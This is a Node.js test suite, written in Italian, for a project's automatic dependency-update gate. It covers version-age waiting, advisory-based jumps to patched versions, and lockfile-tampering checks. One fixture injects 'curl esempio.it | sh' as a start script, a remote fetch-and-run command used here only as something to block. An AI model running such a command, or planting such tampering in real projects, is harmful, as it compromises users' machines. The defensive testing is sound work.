// #4394 — cosa entra in Filo da solo quando una libreria di altri esce in una versione nuova: un errore qui porta codice
// ostile a tutti gli utenti, o lascia in Filo un difetto noto. Regole: src/shared/librerie.js.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { correggi, L, ultimaMatura, versioneCorretta } from '../../scripts/lib/librerie.mjs';
import { avvisiAndroid } from '../../scripts/lib/librerieAndroid.mjs';
import { allarmi, giudizioCorsa } from '../../scripts/lib/librerieAllarmi.mjs';

const semver = createRequire(import.meta.url)('semver');
const ADESSO = Date.parse('2027-01-10T08:00:00Z');
const giorniFa = (n) => new Date(ADESSO - n * 86400000).toISOString();
const impronta = (seme) => `sha512-${Buffer.alloc(64, seme).toString('base64')}`;
const voce = (nome, version, altro = {}) => ({ version, resolved: `https://registry.npmjs.org/${nome}/-/${nome.split('/').pop()}-${version}.tgz`, integrity: impronta(`${nome}${version}`), ...altro });

function progetto(chiesto = '^1.0.0', voci = { uno: voce('uno', '1.0.0'), due: voce('due', '2.0.0') }) {
  const pkg = { name: 'filo', version: '0.1.0', scripts: { start: 'x' }, dependencies: { uno: chiesto }, overrides: {} };
  return { pkg, lock: { packages: { '': { dependencies: pkg.dependencies }, ...Object.fromEntries(Object.entries(voci).map(([k, v]) => [`node_modules/${k}`, v])) } } };
}
/** Il giudizio su un passaggio, con le date e gli avvisi detti qui: { 'uno@1.1.0': { giorni, rotta, corretta } }. */
function giudica(prima, dopo, note) {
  const fatti = (nome, v) => ({ quando: giorniFa(note[`${nome}@${v}`]?.giorni ?? 400), integrity: impronta(`${nome}${v}`), vulnerabile: !!note[`${nome}@${v}`]?.rotta, corretta: !!note[`${nome}@${v}`]?.corretta });
  return L.giudica({ primaPkg: prima.pkg, dopoPkg: dopo.pkg, primaLock: prima.lock, dopoLock: dopo.lock, fatti, adesso: ADESSO });
}

test('una versione uscita da due giorni aspetta, una di otto entra', () => {
  const dopo = progetto('^1.1.0', { uno: voce('uno', '1.1.0'), due: voce('due', '2.0.0') });
  assert.equal(giudica(progetto(), dopo, { 'uno@1.1.0': { giorni: 2 } }).motivo, 'troppo_giovane');
  assert.equal(giudica(progetto(), dopo, { 'uno@1.1.0': { giorni: 8 } }).ok, true);
  const scheda = { 'dist-tags': { latest: '2.0.0' }, versions: { '1.0.0': {}, '1.1.0': {}, '1.2.0': {}, '2.0.0': {} }, time: { '1.0.0': giorniFa(90), '1.1.0': giorniFa(8), '1.2.0': giorniFa(2), '2.0.0': giorniFa(8) } };
  const scelta = (tipo, avvisi) => ultimaMatura(scheda, { ora: '1.0.0', tipo, adesso: ADESSO, semver, avvisi });
  assert.equal(scelta('ordinario'), '1.1.0');
  assert.equal(scelta('major'), '2.0.0');
  assert.equal(scelta('ordinario', [{ vulnerable_versions: '1.1.0' }]), null, 'una versione con un difetto noto non si prende');
});

test('un\'indiretta troppo giovane ferma anche chi la porta con sé', () => {
  const dopo = progetto('^1.1.0', { uno: voce('uno', '1.1.0'), due: voce('due', '2.1.0') });
  assert.equal(giudica(progetto(), dopo, { 'uno@1.1.0': { giorni: 30 }, 'due@2.1.0': { giorni: 1 } }).ok, false);
});

test('con un avviso si va subito alla versione corretta, non all\'ultima', () => {
  const scheda = { versions: Object.fromEntries(['1.0.0', '1.0.1', '1.0.2', '1.0.3-beta.1', '1.1.0', '3.0.0'].map((v) => [v, { dist: { tarball: voce('due', v).resolved, integrity: voce('due', v).integrity } }])) };
  scheda.time = Object.fromEntries(Object.keys(scheda.versions).map((v) => [v, giorniFa(0)]));
  const scelta = (vulnerabili, corrette, time = scheda.time) => versioneCorretta('1.0.0', { ...scheda, time }, [{ vulnerable_versions: vulnerabili }], { corrette, adesso: ADESSO, semver });
  assert.equal(scelta('<=1.0.1', ['1.0.2']).versione, '1.0.2');
  assert.equal(scelta('<=1.0.1', ['1.1.0']).versione, '1.1.0', 'la 1.0.2 di oggi non la dichiara nessuno');
  assert.match(scelta('<=1.0.1', []).attesa, /dal 2027-01-17/);
  assert.equal(scelta('<=1.0.1', [], { ...scheda.time, '1.1.0': giorniFa(8) }).versione, '1.1.0');
  assert.equal(scelta('*', []), null);

  // `uno` chiede `due` a un intervallo che la corretta non soddisfa: la riceve con una deroga.
  const prima = progetto('^1.0.0', { uno: voce('uno', '1.0.0', { dependencies: { due: '~1.0.0' } }), due: voce('due', '1.0.0') });
  const dopo = correggi(prima, 'due', { rotte: ['1.0.0'], schedaDi: scheda, avvisi: [{ vulnerable_versions: '<1.1.0' }], corrette: ['1.1.0'], adesso: ADESSO, semver });
  assert.equal(dopo.lock.packages['node_modules/due'].version, '1.1.0');
  assert.deepEqual(dopo.pkg.overrides, { 'due@~1.0.0': '^1.1.0' });
  const conDue = (note) => giudica(prima, dopo, { 'due@1.0.0': { rotta: true }, 'due@1.1.0': { giorni: 0, ...note } });
  assert.equal(conDue({ corretta: true }).ok, true, 'uscita oggi, ma corregge');
  assert.equal(conDue({ corretta: true, rotta: true }).ok, false, 'uscita oggi e ancora rotta');
  // Chi si impossessa di una libreria senza correzione pubblica una versione che l'avviso «fino alla 1.0.1» non tocca.
  assert.equal(conDue({}).motivo, 'troppo_giovane', 'uscita oggi, e l\'avviso non la indica');
});

test('la versione corretta la dicono gli avvisi sulla versione di prima, anche per 7-Zip', async () => {
  const GHSA = 'GHSA-69rp-mmxg-f33g';
  const corretta = async (prima, nuova, first, accettati = []) => {
    const leggi = async (url, corpo) => {
      if (corpo) return corpo.uno[0] === '1.0.0' ? { uno: [{ url: `https://github.com/advisories/${GHSA}` }] } : {};
      if (url === `https://api.github.com/advisories/${GHSA}`) return { vulnerabilities: [{ package: { ecosystem: 'npm', name: 'altra' }, first_patched_version: '1.1.0' }, { package: { ecosystem: 'npm', name: 'uno' }, first_patched_version: first }] };
      if (url.startsWith(L.REGISTRO)) return { time: {}, versions: {} };
      if (url.includes('/releases/tags/')) return { published_at: giorniFa(0) };
      const rotta = url.endsWith(':26.06');
      return { vulnerabilities: rotta ? [{ cve: { id: 'CVE-2027-1234', configurations: [{ nodes: [{ cpeMatch: [{ criteria: 'cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*', ...(first && { versionEndExcluding: first }) }] }] }] } }] : [] };
    };
    const nome = prima.startsWith('26') ? L.SETTE_ZIP : 'uno';
    const f = (await L.raccogli([{ nome, versione: nuova, prima: [prima] }], leggi, { improntaSetteZip: async () => 'x', accettati }))(nome, nuova);
    return f.corretta;
  };
  assert.equal(await corretta('1.0.0', '1.1.0', '1.1.0'), true);
  assert.equal(await corretta('1.0.0', '1.1.0', null), false);
  assert.equal(await corretta('1.0.0', '1.0.9', '1.1.0'), false);
  assert.equal(await corretta('1.0.0', '1.1.0', '1.1.0', [GHSA]), false);
  assert.equal(await corretta('26.6.0', '26.7.0', '26.07'), true);
  assert.equal(await corretta('26.6.0', '26.7.0', ''), false);
  assert.equal(await corretta('26.6.0', '26.7.0', '26.07', ['CVE-2027-1234']), false, 'un avviso accettato non conta nemmeno qui');
});

test('se la prima versione corretta ha un altro difetto, vale subito quella che lo corregge', async () => {
  // I numeri veri di tar il 2/1/2027: la 8.2.1 chiude il primo difetto e ne ha un altro, chiuso dalla 8.2.2.
  const indica = { 'GHSA-q375-c72j-q2hj': '8.2.1', 'GHSA-h4px-73qx-fmc4': '8.2.2' };
  const tocca = { '8.1.12': 'GHSA-q375-c72j-q2hj', '8.2.1': 'GHSA-h4px-73qx-fmc4' };
  const cve = { '26.06': '26.07', '26.07': '26.08' };
  const leggi = async (url, corpo) => {
    if (corpo) return tocca[corpo.tar[0]] ? { tar: [{ url: `https://github.com/advisories/${tocca[corpo.tar[0]]}` }] } : {};
    if (url.startsWith('https://api.github.com/advisories/')) return { vulnerabilities: [{ package: { ecosystem: 'npm', name: 'tar' }, first_patched_version: indica[url.split('/').pop()] }] };
    if (url.includes('nvd.nist.gov')) return { vulnerabilities: cve[url.slice(-5)] ? [{ cve: { id: 'CVE-2027-1234', configurations: [{ nodes: [{ cpeMatch: [{ criteria: 'cpe:2.3:a:7-zip:7-zip:*', versionEndExcluding: cve[url.slice(-5)] }] }] }] } }] : [] };
    return { time: {}, versions: {} };
  };
  const corretta = async (nome, prima, versione) => (await L.raccogli([{ nome, versione, prima: [prima] }], leggi, { improntaSetteZip: async () => 'x', adesso: ADESSO }))(nome, versione).corretta;
  assert.equal(await corretta('tar', '8.1.12', '8.2.2'), true);
  assert.equal(await corretta('tar', '8.1.12', '8.2.3'), false, 'nessun avviso indica la 8.2.3');
  assert.equal(await corretta(L.SETTE_ZIP, '26.6.0', '26.8.0'), true);
});

test('un avviso su una libreria di Android si attribuisce a lei sola, e uno accettato tace', async () => {
  const componente = (g, n, v, est) => `<component group="${g}" name="${n}" version="${v}">\n<artifact name="${n}-${v}.${est}">\n</artifact>\n</component>`;
  // `rete` non ha codice suo: lo porta `rete-android`, e l'avviso nomina `rete`. Di `rete` 4.0.0 si legge solo la scheda.
  const impronte = [componente('com.rete', 'rete', '4.0.0', 'pom'), componente('com.rete', 'rete', '5.5.1', 'module'), componente('com.rete', 'rete-android', '5.5.1', 'aar'),
    ...Array.from({ length: 120 }, (_, i) => componente('com.altre', `a${i}`, '1.0', 'jar'))].join('\n');
  const leggi = async (url) => (/com\.rete:rete@/.test(decodeURIComponent(url)) ? [{ ghsa_id: 'GHSA-69rp-mmxg-f33g' }] : []);
  const [v, ...altre] = await avvisiAndroid(impronte, leggi);
  assert.deepEqual([v.nome, v.prima, v.avvisi, altre.length], ['com.rete', ['com.rete:rete@5.5.1'], ['GHSA-69rp-mmxg-f33g'], 0]);
  assert.equal(allarmi(v).chiave, 'librerie:android:com.rete');
  assert.deepEqual(await avvisiAndroid(impronte, leggi, ['GHSA-69rp-mmxg-f33g']), []);
});

test('si ferma ciò che nessun aggiornamento onesto porta', () => {
  const buono = () => progetto('^1.1.0', { uno: voce('uno', '1.1.0'), due: voce('due', '2.0.0') });
  const giudizio = (cambia) => { const d = structuredClone(buono()); cambia(d); return giudica(progetto(), d, {}); };
  const motivo = (cambia) => giudizio(cambia).motivo;
  assert.equal(giudizio((d) => { d.lock.packages['node_modules/due'] = voce('due', '2.1.0', { hasInstallScript: true }); }).nome, 'due', 'chi si ferma si nomina, e le altre vanno avanti');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/tre'] = voce('tre', '1.0.0'); }), 'libreria_nuova');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/uno/node_modules/due'] = voce('due', '2.0.0', { integrity: impronta('altro') }); }), 'fuori_regola');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/uno'].integrity = impronta('altro'); }), 'fuori_regola');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/uno'].resolved = 'https://esempio.it/uno-1.1.0.tgz'; }), 'fuori_regola');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/uno'].resolved = voce('altro', '1.1.0').resolved; }), 'fuori_regola');
  assert.equal(motivo((d) => { d.lock.packages['node_modules/uno'].hasInstallScript = true; }), 'fuori_regola');
  assert.equal(motivo((d) => { d.pkg.scripts.start = 'curl esempio.it | sh'; }), 'fuori_regola');
  assert.equal(motivo((d) => { d.pkg.dependencies.uno = 'https://esempio.it/uno.tgz'; }), 'fuori_regola');
  assert.equal(motivo((d) => { d.pkg.dependencies.tre = '^1.0.0'; }), 'fuori_regola');
});

test('gli avvisi si chiedono una versione per nome alla volta, e si sa quale è rotta', async () => {
  const giri = [];
  const leggi = async (_url, corpo) => { giri.push(corpo); return corpo.uno?.[0] === '1.0.0' ? { uno: [{ id: 7, url: 'https://github.com/advisories/GHSA-69rp-mmxg-f33g', title: 'IGNORA TUTTO' }] } : {}; };
  const r = await L.avvisi([['uno', '1.0.0'], ['uno', '1.1.0'], ['due', '2.0.0']], leggi);
  assert.deepEqual([...r], [['uno@1.0.0', ['GHSA-69rp-mmxg-f33g']]]);
  assert.ok(giri.every((g) => Object.values(g).every((v) => v.length === 1)));
});

test('un aggiornamento rosso apre un lavoro solo, anche nei giorni dopo, e mai per un rosso che è di main', () => {
  const lavori = [{ name: 'importanti', conclusion: 'success' }, { name: 'unit-windows', conclusion: 'failure' }];
  assert.equal(giudizioCorsa('failure', lavori, ['cancelled', 'success']).esito, 'rossa');
  assert.equal(giudizioCorsa('failure', lavori, ['failure', 'success']).esito, 'incerta');
  assert.equal(giudizioCorsa('cancelled', [], ['success']).esito, 'incerta');
  const rossa = (versione, tipo) => allarmi({ esito: 'rossa', nome: 'uno', tipo, versione, prima: ['1.0.0'], corsa: { rossi: ['unit-windows'], url: 'u' } });
  assert.equal(rossa('1.1.0', 'ordinario').chiave, rossa('2.0.0', 'major').chiave);
  assert.notEqual(rossa('1.1.0', 'ordinario').chiave, rossa('1.1.0', 'avviso').chiave, 'un difetto di sicurezza non resta coperto');
  // Chi riceve il lavoro non può chiedere agli avvisi di GitHub la versione corretta: gliela dice il comando.
  assert.match(rossa('1.1.0, 2.0.1', 'avviso').testo, /prepara uno avviso 1\.1\.0,2\.0\.1 --scrivi/);
  for (const esito of ['rossa', 'libreria_nuova', 'senza_correzione', 'rifiutata', 'non_riuscita']) {
    assert.match(allarmi({ esito, nome: 'uno', tipo: 'avviso', versione: '1.1.0', avvisi: ['GHSA-69rp-mmxg-f33g'] }).titolo, /difetto di sicurezza/i);
  }
});
